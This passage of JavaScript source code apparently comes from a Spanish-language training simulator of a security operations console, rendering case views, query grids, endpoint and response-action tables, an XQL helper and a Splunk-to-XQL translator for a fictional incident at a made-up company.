    const info = { 'Identity Name': i.user_name, 'Identity Sub Type': 'IAM Role', 'Identity Invoke By Type': 'AssumedRole', 'Caller IP': c.ip, 'Caller IP ASN': c.asn, 'Identity Type': 'SERVICE_ACCOUNT', 'Identity Invoke By Name': c.invoker, 'Caller IP Geolocation': c.geo, 'User Agent': c.ua };
    return `<div class="cx-cbar"><b>AMAZON | AWS | ${c.account}</b><span class="cx-muted">Issue: ${esc(i.alert_name)}</span><span>Case ID: ${link(`case|${i.incident_id}`, i.incident_id)}</span><span class="cx-right">${btn(`rawlog|${i.alert_id}`, 'View Raw Log')}</span></div>
      <div class="cx-cgrid"><aside class="cx-cside"><h4>Information Overview</h4><dl class="cx-dl">${Object.entries(info).map(([k, v]) => `<dt>${k}</dt><dd>${esc(v)}</dd>`).join('')}</dl></aside>
      <div class="cx-graph cx-cloud"><div class="cx-cn">🌐<b>${c.ip}</b><small>Caller IP</small></div><i class="cx-arr">→</i><div class="cx-cn on"><span class="cx-tri" data-tip="1 issue: ${esc(i.alert_name)}">▲<i>1</i></span>👤<b>${esc(i.user_name)}</b><small>Identity</small></div><i class="cx-arr">→<small>: SUCCESS</small></i><div class="cx-cn">🔑<b>IDENTITY_ACCESS_MANAGE…</b><small>Resource</small></div>
        <p class="cx-why">En la nube no hay procesos: la tarjeta une quién (identidad), desde dónde (IP) y sobre qué recurso actuó. Aquí la IP del brute force usó la sesión robada para asumir un rol de despliegue.</p></div></div>
      <section class="cx-panel"><div class="cx-tabs">${[['Issues', 1], ['All Events', c.events]].map(([t, n]) => `<button type="button" data-cx="ctab|${t}" class="${t === tab ? 'on' : ''}" aria-pressed="${t === tab}">${t} <b>${n}</b></button>`).join('')}</div>
      ${tab === 'Issues' ? table(['Timestamp', 'Issue Name', 'Severity', 'Source'], [`<tr><td>${fmtDate(i._time)}</td><td>${esc(i.alert_name)}</td><td>${sev(i.severity)}</td><td>${esc(i.alert_source)}</td></tr>`])
        : table(['Timestamp', 'Cloud Provider', 'Project', 'Identity Name', 'Operation', 'Result'], evs.map(x => `<tr><td>${x.t}</td><td>AWS</td><td>${c.account}</td><td>${esc(i.user_name)}</td><td>${x.op}</td><td class="${x.res === 'SUCCESS' ? '' : 'bad'}">${x.res}</td></tr>`))}</section>`;
  }

  // ---------------------------------------------------------------- tablas de consultas (resultados, Query Center y programadas)
  const COLS = {
    queries: { name: 'Query Name', exec: 'Execution ID', id: 'Query ID', status: 'Query Status', n: 'Num of Results', xql: 'Query Description', by: 'Created By', sec: 'Duration (sec)', saved: 'Results Saved', ts: 'Timestamp' },
    sched: { name: 'Query Name', when: 'Schedule Time', next: 'Next Execution', id: 'Query ID', by: 'Created By', xql: 'Query Description' },
  };
  const gridRows = key => key === 'res' ? (S.q.res ? S.q.res.rows : []) : S[key];
  const gridCols = key => key === 'res' ? (S.q.res ? S.q.res.columns : []) : S.cols[key];
  function cellText(key, row, k) {
    const v = k === 'next' ? (row.nextMs ? fmtDate(row.nextMs) : 'Ya se ejecutó') : row[k];
    if (v === null || v === undefined) return 'null';
    return key === 'res' && k === '_time' ? fmtDate(v) : typeof v === 'object' ? JSON.stringify(v) : String(v);
  }
  const visible = key => gridRows(key).map((r, i) => [r, i]).filter(([r]) => S.flt[key].every(f => (cellText(key, r, f.k) === f.v) !== f.hide));
  // Nodo de la cadena que corresponde a una fila de xdr_data; null = actividad normal, sin cadena en el simulador
  function nodeOf(r) {
    const ch = CHAINS[r.agent_hostname], t = r._time && hhmm(r._time), same = (a, b) => String(a).toLowerCase() === String(b).toLowerCase();
    if (!ch || !t) return null;
    if (r.action_process_image_name) return ch.nodes.find(n => n.time === t && same(n.name, r.action_process_image_name)) || null;
    const mine = ch.nodes.filter(n => same(n.name, r.actor_process_image_name));
    return mine.filter(n => n.time <= t).pop() || mine[0] || null;
  }
  // "view highlight": pinta las celdas que contienen los valores pedidos
  const marked = (r, k) => { const v = S.q.res.view; return v && v.kind === 'highlight' && v.fields.includes(k) && v.values.some(x => cellText('res', r, k).toLowerCase().includes(String(x).toLowerCase())); };
  const found = key => `Found ${visible(key).length.toLocaleString('en')} results${S.sel && S.sel.key === key ? `, 1 Selected (${link('unselect', 'Clear Selection')})` : ''}`;
  function grid(key, empty, extra) {
    const cols = gridCols(key), rows = visible(key);
    const chips = S.flt[key].map((f, n) => `<button type="button" class="cx-btn cx-chip on" data-cx="unfilter|${key}|${n}">${esc(f.k)} ${f.hide ? '≠' : '='} ${esc(f.v.slice(0, 40))} ✕</button>`).join('');
    const label = k => key === 'res' ? k.toUpperCase() : COLS[key][k];
    return `${chips ? `<div class="cx-row">${chips}${key === 'res' ? btn('toxql', '⇥ XQL') : ''}</div>` : ''}` + table(cols.map(k => esc(label(k))).concat(''), rows.slice(0, 200).map(([r, i]) => {
      const node = key === 'res' && nodeOf(r);
      return `<tr data-row="${key}|${i}" ${node ? `data-node="${node.id}"` : ''} class="${S.sel && S.sel.key === key && S.sel.i === i ? 'on' : ''}">${cols.map(k => `<td class="cx-cell ${key === 'res' && marked(r, k) ? 'hl' : ''}">${k === 'name' ? `${r.sched ? '<span data-tip="Viene de una programación.">⇄</span> ' : ''}${key === 'queries' ? link(`qopen|${i}`, esc(r.name)) : esc(r.name)}` : esc(cellText(key, r, k))}</td>`).join('')}
        <td>${extra ? extra(i) : ''}${btn(`menu|${key}|${i}`, '⋮', 'cx-dots', `aria-label="Acciones de la fila ${i + 1}" aria-haspopup="menu"`)}</td></tr>`;
    }), empty);
  }

  // ---------------------------------------------------------------- All Endpoints y Action Center
  const ECOLS = { name: 'Endpoint Name', type: 'Endpoint Type', status: 'Endpoint Status', os: 'Operating System', agent: 'Agent Version', ip: 'IP Address', ipv6: 'IPv6 Address', alias: 'Endpoint Alias', user: 'User', op: 'Operational Status', group: 'Group', seen: 'Last Seen' };
  const ETYPE = { AGENT_TYPE_WORKSTATION: ['Workstation', '💻'], AGENT_TYPE_SERVER: ['Server', '▤'], AGENT_TYPE_KUBERNETES_NODE: ['Kubernetes Node', '☁'] };
  const OSICO = { AGENT_OS_WINDOWS: '⊞', AGENT_OS_LINUX: '🐧', AGENT_OS_MAC: '⌘' };
  const evalue = (e, k) => ({ name: e.endpoint_name, type: ETYPE[e.endpoint_type][0], status: cap(e.endpoint_status.toLowerCase()), os: e.os_full, agent: e.agent_version, ip: e.ip_address, ipv6: e.ipv6, alias: e.alias, user: e.user, op: cap(e.operational_status.toLowerCase().replace('_', ' ')), group: e.group_names, seen: fmtDate(e.last_seen) })[k];
  const eAll = () => S.endpoints.filter(e => !e.deleted);
  function eShown() {
    const l = eAll().filter(e => S.efl.every(f => f.vs.includes(evalue(e, f.k)) === (f.op === '='))), o = S.esort;
    return o ? l.slice().sort((a, b) => String(evalue(a, o.k)).localeCompare(String(evalue(b, o.k)), 'en', { numeric: true }) * o.dir) : l;
  }
  const ecols = () => Object.keys(ECOLS).filter(k => S.ecolv[k]);
  function ecell(e, k) {
    const v = esc(evalue(e, k) || '');
    if (k === 'name') return `<b>${v}</b>${e.pro ? ' <span class="cx-pro" data-tip="Licencia Pro del agente">PRO</span>' : ''}${e.isolated ? ' <em class="bad">Isolated</em>' : ''}`;
    if (k === 'type') return `<span aria-hidden="true">${ETYPE[e.endpoint_type][1]}</span> ${v}`;
    if (k === 'status') return `<span class="cx-dotst ${e.endpoint_status === 'CONNECTED' ? 'on' : ''}"></span> ${v}`;
    return k === 'os' ? `<span aria-hidden="true">${OSICO[e.os_type]}</span> ${v}` : v;
  }
  const APPLIED = ['File Quarantine', 'Block List', 'Allow List', 'Endpoint Isolation', 'External Dynamic List', 'Endpoint Blocked IP Addresses'];
  const AGENT_SCRIPTS = [['get_process_list', 'Lista los procesos que corren en el equipo.', 'Windows, Linux, macOS'], ['list_directories', 'Lista el contenido de una carpeta.', 'Windows, Linux, macOS'], ['kill_process', 'Termina un proceso por nombre o PID.', 'Windows, Linux, macOS'], ['file_delete', 'Borra un archivo.', 'Windows, Linux, macOS'], ['registry_delete', 'Borra una clave o un valor del registro.', 'Windows'], ['execute_commands', 'Ejecuta comandos de shell.', 'Windows, Linux, macOS']];
  const ast = s => /Success/.test(s) ? '<span class="ok" aria-hidden="true">✓</span>' : /Sent/.test(s) ? '<span class="cx-muted" aria-hidden="true">✓</span>' : /Failed/.test(s) ? '<span class="bad" aria-hidden="true">✕</span>' : '<span class="warn" aria-hidden="true">◷</span>';
  const actById = id => S.actions.find(a => a.id === Number(id));
  const aRows = () => S.actions.filter(a => !(S.aarch && a.archived) && (!S.aflt || a.target === S.aflt));
  const isoRows = () => S.endpoints.filter(e => e.isolated && !e.deleted);
  const selected = (n, a) => n ? `, ${n} Selected (${link(a, 'Clear Selection')})` : '';
  // Texto "Found…" de cada tabla con selección; se actualiza sin redibujar al hacer clic derecho
  const FOUND = {
    ep: () => `Found ${eShown().length} out of ${eAll().length} results${selected(S.esel.length, 'eunsel')}`,
    act: () => `Found ${aRows().length} out of ${S.actions.length} results${selected(S.asel.length, 'aunsel')}`,
    eiso: () => { const n = isoRows().length; return `Found ${n} result${n === 1 ? '' : 's'}${selected(S.isosel ? 1 : 0, 'isounsel')}`; },
    adep: () => { const a = actById(S.adet), n = a && a.target ? 1 : 0; return `Found ${n} out of ${n} results${selected(n && S.adsel ? 1 : 0, 'adunsel')}`; },
  };
  const FOUND_ON = { ep: 'endpoints', act: 'actions', eiso: 'actions', adep: 'adetail' };
  const tipl = t => `data-tip="${t}" aria-label="${t}"`;
  function acnav(body) {
    const b = (v, l) => btn(`aview|${v}`, l, `cx-acl ${S.aview === v && S.screen === 'actions' ? 'on' : ''}`);
    return `<div class="cx-acwrap"><nav class="cx-acnav" aria-label="Action Center"><h4>ACTION CENTER</h4>${b('all', 'All Actions')}${btn('acopen', `Currently Applied Actions ${S.acopen ? '▴' : '▾'}`, 'cx-acl', `aria-expanded="${S.acopen}"`)}${S.acopen ? `<div class="cx-acsub">${APPLIED.map(x => b(x, x)).join('')}</div>` : ''}${b('scripts', 'Agent Script Library')}</nav><div class="cx-acmain">${body}</div></div>`;
  }

  // Comandos de XQL Helper: nombre, texto que inserta y para qué sirve
  const STAGES = [['dataset', 'dataset = xdr_data', 'De dónde salen los datos. Siempre va primero.'], ['datamodel', 'datamodel dataset = okta_sso_raw', 'Los mismos datos con nombres de campo comunes (XDM).'], ['filter', '\n| filter event_type = ENUM.PROCESS', 'Deja solo las filas que cumplen la condición.'],
    ['fields', '\n| fields _time, agent_hostname', 'Elige qué columnas ver.'], ['comp', '\n| comp count() as total by agent_hostname', 'Agrupa y calcula: contar, sumar, promediar.'], ['alter', '\n| alter host = lowercase(agent_hostname)', 'Crea o cambia una columna.'],
    ['dedup', '\n| dedup agent_hostname', 'Quita filas repetidas.'], ['sort', '\n| sort desc _time', 'Ordena: asc o desc.'], ['limit', '\n| limit 10', 'Corta la cantidad de filas.'],
    ['replace', '\n| alter corto = replace(agent_hostname, "WS-", "")', 'Cambia un texto por otro dentro de un campo.'], ['if', '\n| alter tipo = if(agent_hostname contains "SRV", "Servidor", "Equipo")', 'Si se cumple la condición usa un valor; si no, el otro.'], ['lowercase', '\n| alter usuario = lowercase(actor_effective_username)', 'Pasa un texto a minúsculas.'],
    ['arrayconcat', '\n| alter nombres = arrayconcat(arraycreate(agent_hostname), arraycreate(event_type))', 'Une dos listas en una.'], ['to_json_string', '\n| alter texto = to_json_string(agent_ip_addresses)', 'Convierte una lista o un JSON en texto.'], ['join', '\n| join type = left (dataset = endpoints | fields endpoint_name, operational_status) as e e.endpoint_name = agent_hostname', 'Junta dos tablas que comparten un dato.']];

  // shortcut: traduce solo búsquedas simples de Splunk (campo=valor, stats count by, table, sort, dedup, head); ampliar si el curso pide más
  function splToXql(spl) {
    const parts = spl.split('|').map(x => x.trim()).filter(Boolean), out = [];
    const list = x => x.trim().split(/[\s,]+/).join(', ');
    let ds = 'xdr_data';
    const where = text => {
      const cond = [...text.matchAll(/(\w+)\s*(!?=)\s*("[^"]*"|[^\s)]+)/g)].flatMap(([, k, op, v]) => {
        v = v.replace(/"/g, '');
        if (/^(index|sourcetype)$/i.test(k)) { ds = /win/i.test(v) ? 'microsoft_windows_raw' : window.XQL_CATALOG.datasets[v] ? v : ds; return []; }
        const name = /^EventCode$/i.test(k) ? 'event_id' : k;
        return [`${name} ${op} ${/^\d+$/.test(v) ? v : `"${v}"`}`];
      });
      if (cond.length) out.push(`filter ${cond.join(' and ')}`);
    };
    for (const [n, p] of parts.entries()) {
      const m = /^(search|where|stats|table|fields|head|sort|dedup)\b\s*(.*)$/i.exec(p), cmd = m && m[1].toLowerCase(), arg = m && m[2];
      const by = cmd === 'stats' && /^count(?:\(\))?(?:\s+as\s+(\w+))?\s+by\s+(.+)$/i.exec(arg);
      if (!m && n === 0) where(p);
      else if (cmd === 'search' || cmd === 'where') where(arg);
      else if (by) out.push(`comp count() as ${by[1] || 'total'} by ${list(by[2])}`);
      else if (cmd === 'table' || cmd === 'fields') out.push(`fields ${list(arg)}`);
      else if (cmd === 'head') out.push(`limit ${parseInt(arg, 10) || 10}`);
      else if (cmd === 'sort') out.push(`sort ${arg.startsWith('-') ? 'desc' : 'asc'} ${arg.replace(/^[-+]\s*/, '').replace(/^count$/, 'total')}`);
      else if (cmd === 'dedup') out.push(`dedup ${list(arg)}`);
      else return { err: `El simulador no sabe traducir: ${p}` };
    }
    return { xql: [`dataset = ${ds}`, ...out].join('\n| ') };
  }

  // ---------------------------------------------------------------- pantallas
  const SCREENS = {
    dashboard() {
      const open = S.cases.filter(c => c.status !== 'Resolved');
      const active = S.issues.filter(i => !i.excluded);
      const bySrc = [...active.reduce((m, i) => m.set(i.alert_source, (m.get(i.alert_source) || 0) + 1), new Map())].sort((a, b) => b[1] - a[1]);
      const tile = (n, label, action) => `<button type="button" class="cx-tile" data-cx="${action}"><b>${n}</b><span>${label}</span></button>`;
      return head('Security Operations', '14 oct 2026 · empresa ficticia ACME') + (S.widgets.length ? `<h3>Widgets XQL</h3><div class="cx-tiles">${S.widgets.map((w, i) => tile(w.n, esc(w.name), `wopen|${i}`)).join('')}</div>` : '') + `<div class="cx-tiles">
        ${tile(open.length, 'Casos abiertos', 'go|cases')}${tile(active.filter(i => i.severity === 'critical' || i.severity === 'high').length, 'Issues críticos y altos', 'go|issues')}
        ${tile(S.endpoints.filter(e => e.endpoint_status === 'CONNECTED').length + '/' + S.endpoints.length, 'Agentes conectados', 'go|endpoints')}${tile(S.actions.length, 'Acciones de respuesta', 'go|actions')}</div>
        <div class="cx-cols"><section class="cx-panel"><h3>Casos por puntuación</h3>${S.cases.slice().sort((a, b) => b.score - a.score).map(c => `<div class="cx-bar">${link(`case|${c.id}`, `ID-${c.id}`)}<span><i class="${c.sev}" style="width:${c.score}%"></i></span><b>${c.score}</b></div>`).join('')}</section>
        <section class="cx-panel"><h3>Issues por origen</h3>${bySrc.map(([k, n]) => `<div class="cx-bar"><em>${esc(k)}</em><span><i style="width:${n / bySrc[0][1] * 100}%"></i></span><b>${n}</b></div>`).join('')}</section></div>`;
    },

    cases() {
      const rows = caseRows();
      if (S.cview === 'table' || !theCase()) {
        return head('Cases', `Found ${rows.length} out of ${S.cases.length} results`, btn('cnew', '+ New Case', 'primary') + btn('cview|split', '▥', 'cx-dots', 'aria-label="Cambiar a vista dividida" data-tip="Vista dividida: la lista a la izquierda y el detalle del caso a la derecha"'))
          + `<div class="cx-row"><label>Choose View <select data-cx-change="cmine" class="cx-in"><option value="">*All Cases</option><option value="1" ${S.cmine ? 'selected' : ''}>My Cases</option></select></label>${caseFilters()}</div>`
          + table(['', 'Case ID', 'Case Name', 'Tags', 'Case Domain', 'Status', 'Last Updated', 'Severity', 'Score', 'Assignee'], rows.map(c => `<tr data-row="crow|${c.id}">
            <td>${btn(`cstar|${c.id}`, c.starred ? '★' : '☆', 'cx-dots', `aria-label="Destacar ID-${c.id}" aria-pressed="${!!c.starred}"`)}</td><td>${link(`case|${c.id}`, `ID-${c.id}`)}</td><td>${link(`case|${c.id}`, esc(c.title || c.name))}</td>
            <td class="cx-tags">${(c.tags || []).slice(0, S.tmore[c.id] ? 99 : 2).map((t, k) => btn(`ctag|${c.id}|${k}`, `<b>${t[0]}</b> ${esc(t[1])}`, 'cx-tag', `data-tip="${{ DS: 'Data source', EG: 'Endpoint group', ET: 'Etiqueta' }[t[0]]}: clic para filtrar por esta etiqueta"`)).join('')}${(c.tags || []).length > 2 ? link(`ctmore|${c.id}`, S.tmore[c.id] ? 'Less' : `+${c.tags.length - 2} More`) : ''}</td>
            <td>Security</td><td>${caseStatus(c)}</td><td>${ago(c.upd)}</td><td>${sev(c.sev)}</td><td>${btn(`mscore|${c.id}`, c.score, 'cx-score', 'data-tip="Manage Case Score: por qué tiene este puntaje"')}</td><td>${esc(c.assignee)}</td></tr>`), 'No hay casos con estos filtros.')
          + '<p class="cx-muted">Clic derecho sobre una fila: View Case, Change Status, Change Severity, Change Assignee, Star Case, Manage Case Score…</p>';
      }
      const c = theCase(), all = caseIssues(c.id), list = all.filter(i => S.mins || !i.insight), arts = ARTIFACTS[c.id] || [];
      const hosts = [...new Set(list.map(i => i.host_name).filter(Boolean))], users = [...new Set(list.map(i => i.user_name).filter(Boolean))];
      const issuesOf = ids => S.issues.filter(i => ids.includes(i.alert_id));
      const sources = [...new Set(list.map(i => i.alert_source))];
      const art = (a, k, short) => `<div class="cx-art" data-flt="${esc(a[0].toLowerCase())}"><div class="cx-aline"><b>${esc(a[0])}</b>${a[2] ? ` <span class="cx-muted">(${a[2]})</span>${short ? '' : btn(`copyh|${c.id}|${k}`, '⧉', 'cx-ico', 'aria-label="Copiar hash"')}` : ` <span class="cx-muted">${/^[\d.]+$/.test(a[0]) ? 'IP Address' : 'Domain'}</span>`}
          <span class="cx-right">${a[2] ? (a[3] ? `<span class="ok">✓ ${esc(a[3])}</span>` : '<span class="bad">× Unsigned</span>') : ''}${S.blocklist.includes(a[0]) ? ' <em class="bad">Block list</em>' : S.allowlist.includes(a[0]) ? ' <em class="ok">Allow list</em>' : ''}${short ? '' : btn(`menu|art|${c.id}.${k}`, '⋮', 'cx-dots', `aria-label="Acciones de ${esc(a[0])}" aria-haspopup="menu"`)}</span></div>
          <div class="cx-aline">${a[2] ? `WF <b class="${verdict(a[1])}">${a[1]}</b>${short ? '' : btn(`wfrep|${c.id}|${k}`, '📄', 'cx-ico', 'aria-label="WildFire analysis report" data-tip="WildFire analysis report"')}` : `Reputation <b class="${verdict(a[1])}">${a[1]}</b>`}<span class="cx-right">VT ${a[4]} ${sdots(issuesOf(a[5]))}</span></div></div>`;
      // MITRE: cada issue aporta su táctica y su técnica (sin subtécnica), coloreada por la gravedad más alta
      const tech = list.filter(i => i.mitre_technique && (TACTIC[i.alert_id] || i.tactic)).map(i => ({ ta: TACTIC[i.alert_id] || i.tactic, id: i.mitre_technique.split(' ')[0].split('.')[0], sev: i.severity }));
      const techOf = ta => Object.values(tech.filter(x => x.ta === ta).reduce((o, x) => { const t = o[x.id] || (o[x.id] = { id: x.id, n: 0, sev: x.sev }); t.n++; if (SEV.indexOf(x.sev) < SEV.indexOf(t.sev)) t.sev = x.sev; return o; }, {}));
      const panel = (title, body, foot = '') => `<section class="cx-panel"><h3>${title}</h3>${body}${foot}</section>`;
      const tabs = {
        'Overview': () => `<div class="cx-mbar">${btn('mx', S.mx ? '⌃' : '⌄', 'cx-ico', `aria-expanded="${S.mx}" aria-label="Desplegar la matriz MITRE"`)} <b>Case by MITRE | ATT&amp;CK</b> <span class="cx-muted">${new Set(tech.map(x => x.ta)).size} Tactics and ${new Set(tech.map(x => x.id)).size} Techniques</span><label class="cx-right"><input type="checkbox" data-cx-change="mins" ${S.mins ? 'checked' : ''}> Include Case Insights</label></div>
          ${S.mx ? `<div class="cx-matrix">${TACTICS14.map(ta => { const t = techOf(ta); return `<div class="${t.length ? '' : 'empty'}"><h5 title="${ta}">${ta}</h5>${t.map(x => `<div class="cx-tech ${x.sev}"><b>${x.n}</b> ${esc(TECH_NAME[x.id] || x.id)} <small>${x.id}</small></div>`).join('')}</div>`; }).join('')}</div>`
            : `<div class="cx-mitre cx-m14">${TACTICS14.map(ta => { const n = tech.filter(x => x.ta === ta).length; return `<div class="${n ? 'on' : 'empty'}" title="${ta}"><b>${n || ''}</b>${n || ta.length < 13 ? ta : ta.slice(0, 10) + '…'}</div>`; }).join('')}</div>`}
          <div class="cx-ov">${panel('Issues', `<div class="cx-big">${list.length}</div><span class="cx-muted">Total Issues</span>${SEV.filter(s => list.some(i => i.severity === s)).map(s => `<div class="cx-bar"><em>${cap(s)}</em><span><i class="${s}" style="width:${list.filter(i => i.severity === s).length / list.length * 100}%"></i></span><b>${list.filter(i => i.severity === s).length}</b></div>`).join('')}${link('tab|Issues & Insights', 'See all ›')}`)}
          ${panel(`Issue Sources (${sources.length})`, `<h4>Detection Methods</h4>${sources.map(s => `<div class="cx-line">${esc(s)}<em>${list.filter(i => i.alert_source === s).length}</em></div>`).join('')}<h4>Data Sources</h4>${[...new Set(sources.map(s => DATA_SRC[s] || s))].map(s => `<div class="cx-line">${esc(s)}</div>`).join('')}`)}
          ${(() => { const runs = S.pbruns.filter(r => list.some(i => i.alert_id === r.issue)).concat(S.running && list.some(i => i.alert_id === S.issue) ? [{ issue: S.issue, name: 'Malware Investigation and Response', st: S.step.ask && /^Esperando/.test(S.step.ask) ? 'Waiting' : 'Completed' }] : []), done = runs.filter(r => r.st === 'Completed').length;
            return panel('Automation', `<p><b>${done}</b> Playbook${done === 1 ? '' : 's'} complete${runs.length > done ? ` · <b>${runs.length - done}</b> waiting` : ''}</p>${runs.map(r => `<div class="cx-line">${link(`pbopen|${r.issue}`, `${r.issue} - ${esc(r.name)}`)}<em class="${r.st === 'Completed' ? 'ok' : 'warn'}">${r.st}</em></div>`).join('')}<p class="cx-muted">${list.length - runs.length} Issues didn't trigger a playbook</p>${list.some(i => i.alert_id === 1003) && !S.running ? '<p>Recommended: <b>Malware Investigation and Response</b> (issue 1003)</p>' : ''}`, link('tab|Issues & Insights', 'View in Issues & Insights tab ›')); })()}
          ${panel(`Artifacts (${arts.length})`, arts.slice(0, 3).map((a, k) => art(a, k, true)).join('') || '<p>No Artifacts Data</p>', arts.length > 3 ? link('tab|Key Assets & Artifacts', 'See all ›') : '')}
          ${panel(`Assets (${hosts.length + users.length})`, hosts.map(h => `<div class="cx-line">🖥 ${esc(h)}</div>`).join('') + users.map(u => `<div class="cx-line">👤 ${esc(u)}</div>`).join('') || '<p>Sin activos internos identificados.</p>')}</div>`,
        'Key Assets & Artifacts': () => `<div class="cx-cols"><section class="cx-panel"><h3>Artifacts (${arts.length}) ${arts.some(a => /Malware|Malicious/.test(a[1])) ? '<span class="bad" data-tip="Hay artefactos maliciosos">⚠</span>' : ''}</h3><input class="cx-in" data-fs placeholder="Search..." aria-label="Buscar artefacto">${arts.map((a, k) => art(a, k)).join('') || '<p>No Artifacts Data</p>'}<p class="cx-muted">Artefacto: lo que participó en el ataque (archivo, hash, IP, dominio).</p></section>
          <section class="cx-panel"><h3>Assets (${hosts.length + users.length})</h3>
            <div class="cx-asub"><h4>Hosts (${hosts.length})</h4><input class="cx-in" data-fs placeholder="Search..." aria-label="Buscar host">${hosts.length ? '<label class="cx-muted"><input type="checkbox" data-cx-change="hall"> Select All</label>' : ''}${hosts.map(h => { const e = ep(h); return `<div class="cx-asset" data-flt="${esc(h.toLowerCase())}"><input type="checkbox" class="cxH" aria-label="Elegir ${esc(h)}"> <span aria-hidden="true">${e && e.os_type === 'AGENT_OS_LINUX' ? '🐧' : '🖥'}</span><span class="cx-dotst ${e && e.endpoint_status === 'CONNECTED' ? 'on' : ''}"></span> <b>${esc(h)}</b> <span class="cx-muted">${e ? e.ip_address : ''}</span> ${e ? `<span class="cx-tag"><b>EG</b> ${esc(e.group_names)}</span>` : ''}${e && e.isolated ? ' <em class="bad">Isolated</em>' : ''}<span class="cx-right">${sdots(list.filter(i => i.host_name === h))}${e ? btn(`menu|chost|${h}`, '⋮', 'cx-dots', `aria-label="Acciones de ${esc(h)}" aria-haspopup="menu"`) : ''}</span></div>`; }).join('') || '<p>Ninguno.</p>'}</div>
            <div class="cx-asub"><h4>Users (${users.length})</h4><input class="cx-in" data-fs placeholder="Search..." aria-label="Buscar usuario">${users.map(u => `<div class="cx-asset" data-flt="${esc(u.toLowerCase())}"><span aria-hidden="true">👤</span> <b>${esc(u)}</b><span class="cx-right">${sdots(list.filter(i => i.user_name === u))}${btn('menu|cuser|x', '⋮', 'cx-dots', `aria-label="Acciones de ${esc(u)}" aria-haspopup="menu"`)}</span></div>`).join('') || '<p>Ninguno.</p>'}</div>
            <p class="cx-muted">Activo: lo que fue afectado y proteges (equipo, usuario).</p></section></div>`,
        'Issues & Insights': () => issueTable(all),
        'Timeline': () => `<ol class="cx-tl">${list.slice().sort((a, b) => a._time - b._time).map(i => `<li><time>${hhmm(i._time)}</time> <b>${esc(i.alert_name)}</b> ${i.host_name ? `en ${esc(i.host_name)}` : ''}<div class="cx-muted">Entró al caso porque ${WHY_IN_CASE[i.alert_id] || 'comparte datos con el resto del caso (host, usuario o IP)'}.</div></li>`).join('')}</ol>`,
        'Case War Room': () => {
          const KINDS = [['chat', 'Chats'], ['note', 'Notes'], ['file', 'Files'], ['history', 'Case History'], ['cmd', 'Commands and playbook tasks'], ['tags', 'Tags']], tags = [...new Set(S.war.flatMap(w => w.tags))];
          const shown = S.war.map((w, k) => [w, k]).filter(([w]) => !S.wf[w.note ? 'note' : w.kind] && !(S.wf.tags && w.tags.length) && (!S.wtag || w.tags.includes(S.wtag)));
          return `<div class="cx-wfil">${KINDS.map(([k, l]) => `<label><input type="checkbox" data-cx-change="wf|${k}" ${S.wf[k] ? '' : 'checked'}> ${l}</label>`).join('')}<select data-cx-change="wtag" class="cx-in" aria-label="Filtrar por tag"><option value="">Choose tag</option>${tags.map(t => `<option ${t === S.wtag ? 'selected' : ''}>${esc(t)}</option>`).join('')}</select>${link('wclear', 'Clear filter')}</div>
          <div class="cx-war" aria-live="polite"><div class="cx-wdate">Oct 14th 2026</div>${shown.map(([w, k]) => `<div class="cx-went ${w.note ? 'note' : ''}"><span class="cx-av ${w.who === 'DBot' || w.who === 'Playbook' ? 'bot' : ''}" aria-hidden="true">${esc(w.who[0])}</span><div><div class="cx-whead"><b>${esc(w.who)}</b> <time>Oct 14th 2026 ${w.t}</time>${w.note ? ' <em>Note</em>' : ''}${w.tags.map(t => `<span class="cx-tag">${esc(t)}</span>`).join('')}<span class="cx-right">${btn(`menu|went|${k}`, 'Actions ⌄', 'cx-link', 'aria-haspopup="menu"')}</span></div>${w.cmd && w.who !== 'Tú' ? `<div class="cx-wcmd">Command: ${esc(w.cmd)}</div>` : ''}<pre class="${w.kind === 'cmd' && w.who !== 'Tú' ? 'mono' : ''}">${esc(w.text.length > 400 ? w.text.slice(0, 400) + '\n…' : w.text)}</pre></div></div>`).join('') || '<p class="cx-muted">No entries to show. Try changing the filters.</p>'}</div>
          <div class="cx-row"><span class="cx-muted">Ejemplos:</span>${['!ip ip=185.220.101.47', '!Print value="hola"', '!Set key=Responsable value=SOC', '/assign', '@equipo revisen este caso'].map(x => btn(`fill|${x}`, esc(x), 'cx-chip')).join('')}</div>
          <form class="cx-cli" data-cx-form="war"><span class="cx-bang" aria-hidden="true">!</span><div class="cx-cliw"><div id="cxBang" class="cx-bangpop" hidden></div><input id="cxWarIn" class="cx-in" autocomplete="off" aria-label="Línea de comandos de la War Room" placeholder="Focus on the CLI field using ctrl+;  (! comandos, / acciones, @ personas)"></div>${btn('war-send', '➤', 'primary', 'aria-label="Enviar"')}</form>`;
        },
        'Executions': () => hosts.filter(h => CHAINS[h]).map(h => { const ch = CHAINS[h], n = ch.nodes.find(x => x.id === ch.cgo), i = list.find(x => x.host_name === h && chainOf(x)); return i ? `<section class="cx-panel"><h3>${h}</h3><div class="cx-line">CGO: <b>${n.name}</b><em>${ch.nodes.length} procesos</em>${link(`card|${i.alert_id}`, 'Open Causality View')}</div></section>` : ''; }).join('') || '<p>Este caso no tiene procesos de un equipo con agente: no hay cadenas que mostrar.</p>',
      };
      const bar = SEV.map(s => { const n = list.filter(i => i.severity === s).length; return n ? `<i class="${s}" style="flex:${n}"></i>` : ''; }).join('');
      return `<div class="cx-split ${S.ccol ? 'col' : ''}"><div class="cx-list">${S.ccol ? btn('ccol', '›', 'cx-dots', 'aria-label="Mostrar la lista de casos"') : `<div class="cx-lhead"><h2>Cases</h2>${btn('cview|table', '☰', 'cx-dots', 'aria-label="Cambiar a vista de tabla" data-tip="Vista de tabla"')}${btn('ccol', '‹', 'cx-dots', 'aria-label="Ocultar la lista de casos"')}</div>
          <small class="cx-muted">Found ${rows.length} out of ${S.cases.length} results</small>${caseFilters()}<label class="cx-muted">Sort By <select data-cx-change="csort" class="cx-in">${[['upd', 'Last Updated'], ['score', 'Score'], ['sev', 'Severity']].map(([v, l]) => `<option value="${v}" ${v === S.csort ? 'selected' : ''}>${l}</option>`).join('')}</select></label>
          ${rows.map(x => `<button type="button" class="cx-case ${x.id === c.id ? 'on' : ''}" data-cx="case|${x.id}" ${x.id === c.id ? 'aria-current="true"' : ''}><span class="cx-cl"><small>Updated ${ago(x.upd)}</small><span>${x.starred ? '★' : '☆'}</span></span><span class="cx-cl"><span><span class="cx-sev ${x.sev}">${x.sev[0].toUpperCase()}</span> <b class="cx-score">${x.score}</b> <em>Security</em></span></span><span>ID-${x.id} | ${esc(x.title || x.name)}</span><span class="cx-cl"><em>👤 ${esc(x.assignee)}</em><em>${caseStatus(x)}</em></span></button>`).join('')}`}</div>
